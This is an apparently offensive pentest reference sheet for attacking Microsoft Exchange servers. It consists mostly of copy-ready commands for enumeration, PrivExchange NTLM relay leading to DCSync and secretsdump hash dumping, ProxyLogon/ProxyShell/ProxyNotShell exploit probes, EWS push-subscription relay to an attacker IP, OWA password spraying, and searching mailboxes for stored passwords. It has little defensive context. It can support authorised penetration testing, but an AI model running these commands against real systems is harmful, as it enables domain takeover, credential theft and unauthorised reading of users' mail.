# Microsoft Exchange Attacks

Reference for enumerating and assessing Microsoft Exchange servers in an Active Directory environment (`PrivExchange`, `ProxyLogon`, `ProxyShell`, `ProxyNotShell`, Exchange NTLM relay, GAL enumeration, OWA spraying, and EWS mailbox search).

---

## 1. Exchange Enumeration

```bash
# DNS discovery
nslookup -type=MX <DOMAIN> <DC_IP>
nslookup autodiscover.<DOMAIN>
nslookup mail.<DOMAIN>

# Endpoint & NTLM header version check
curl -k https://<EXCHANGE_IP>/owa/
curl -k https://<EXCHANGE_IP>/ews/exchange.asmx
curl -k https://<EXCHANGE_IP>/mapi/
curl -k https://<EXCHANGE_IP>/ecp/
curl -k https://<EXCHANGE_IP>/autodiscover/autodiscover.xml
curl -k -s --ntlm -u ':' https://<EXCHANGE_IP>/ews/exchange.asmx | grep -i 'x-owa-version\|x-powered-by'
nmap -p 25,80,110,143,443,587,993,995 --script smtp-ntlm-info,http-ntlm-info <EXCHANGE_IP>

# LDAP discovery of Exchange servers & PrivExchange WriteDACL check
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Configuration,DC=<DOMAIN>,DC=<TLD>' '(objectClass=msExchExchangeServer)' name networkAddress serialNumber
impacket-dacledit -action read -target-dn 'DC=<DOMAIN>,DC=<TLD>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>' | grep -i 'exchange'
```

```powershell
Get-DomainObjectAcl -Identity 'DC=<DOMAIN>,DC=<TLD>' -ResolveGUIDs | Where-Object {
    $_.IdentityReferenceName -match 'Exchange' -and $_.ActiveDirectoryRights -match 'WriteDacl|GenericAll'
}
```

---

## 2. `PrivExchange` — DCSync via Exchange Permissions

On unpatched Exchange (`2013 < CU22`, `2016 < CU12`, `2019 < CU1`), `Exchange Windows Permissions` holds `WriteDACL` on the domain object. Any mailbox user can trigger an EWS push subscription so Exchange authenticates to `ntlmrelayx` and grants DCSync rights.

```bash
# 1. Start ntlmrelayx targeting LDAP
impacket-ntlmrelayx -t ldap://<DC_IP> --escalate-user '<USERNAME>' -smb2support

# 2. Trigger Exchange outbound auth via PrivExchange
python3 privexchange.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' --attacker-ip <ATTACKER_IP> <EXCHANGE_IP>

# 3. DCSync
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>' -just-dc-ntlm
```

---

## 3. High-Impact Exchange CVEs & NTLM Relay

| Vulnerability / Technique | CVE(s) | Scope / Affected Versions | Check / Tooling |
|---|---|---|---|
| **ProxyLogon** | `CVE-2021-26855` + `CVE-2021-27065` | Pre-auth SSRF + arbitrary file write (Exchange 2013/2016/2019 pre-Mar 2021) | `X-BEResource=localhost~1942062522` / `proxylogon.py` |
| **ProxyShell** | `CVE-2021-34473` + `34523` + `31207` | Pre-auth SSRF + ACL privesc + PowerShell RCE (pre-Apr/May 2021) | `proxyshell_check.py` / `proxyshell.py` / MSF `exchange_proxyshell_rce` |
| **ProxyNotShell** | `CVE-2022-41040` + `CVE-2022-41082` | Authenticated SSRF + PowerShell RCE (pre-Nov 2022) | `CVE-2022-41040.py` |
| **Exchange NTLM Relay** | Misconfig / EWS Push | Relay Exchange outbound EWS callback or OWA auth to LDAPS/SMB | `exchanger.py` / `ruler` + `impacket-ntlmrelayx` |

```bash
# ProxyLogon / ProxyShell / ProxyNotShell endpoint checks
curl -k -s 'https://<EXCHANGE_IP>/ecp/y.js?=autodiscover/autodiscover.json?@<EXCHANGE_IP>/ecp/y.js%3f' -H 'Cookie: X-BEResource=localhost~1942062522' -o /dev/null -w '%{http_code}\n'
curl -sk 'https://<EXCHANGE_IP>/autodiscover/autodiscover.json?@test.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@test.com' -o /dev/null -w '%{http_code}\n'
curl -sk -u '<NETBIOS>\<USERNAME>:<PASSWORD>' 'https://<EXCHANGE_IP>/autodiscover/autodiscover.json?@<TARGET_HOST>/powershell/?X-Rps-CAT=<JWT>' -H 'Content-Type: application/json'

# EWS push subscription relay
impacket-ntlmrelayx -t ldaps://<DC_IP> --escalate-user '<USERNAME>' -smb2support
python3 exchanger.py -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -ah <ATTACKER_IP> '<DOMAIN>'
```

---

## 4. GAL Enumeration, OWA Spraying & EWS Mailbox Access

```bash
# GAL enumeration (Ruler / EWS) & OWA password spray (SprayingToolkit / Ruler / o365spray)
ruler --domain '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' abk
python3 ewsManage.py --email '<USERNAME>@<DOMAIN>' --password '<PASSWORD>' -H '<EXCHANGE_IP>' -f inbox
python3 sprayingtoolkit.py -t 'https://<EXCHANGE_IP>/owa/' -u <USERS_FILE> -p '<PASSWORD>'
ruler --domain '<DOMAIN>' spray --users <USERS_FILE> --passwords <PASSWORDS_FILE> --delay 0 --verbose
python3 o365spray.py --spray -U <USERS_FILE> -P '<PASSWORD>' --domain '<DOMAIN>'
```

```powershell
# MailSniper (Windows): GAL dump, OWA spray, and EWS inbox search
Get-GlobalAddressList -ExchHostname '<EXCHANGE_IP>' -UserName '<USERNAME>' -Password '<PASSWORD>' -OutFile gal.txt
Invoke-PasswordSprayOWA -ExchHostname '<EXCHANGE_IP>' -UserList <USERS_FILE> -Password '<PASSWORD>'
Invoke-SelfSearch -Mailbox '<USERNAME>@<DOMAIN>' -ExchHostname '<EXCHANGE_IP>' -Terms 'password','credentials','vpn'
Invoke-SelfSearch -Mailbox '<TARGET_USER>@<DOMAIN>' -ExchHostname '<EXCHANGE_IP>' -Remote -RemoteMailbox '<TARGET_USER>@<DOMAIN>' -Credential (Get-Credential)
```
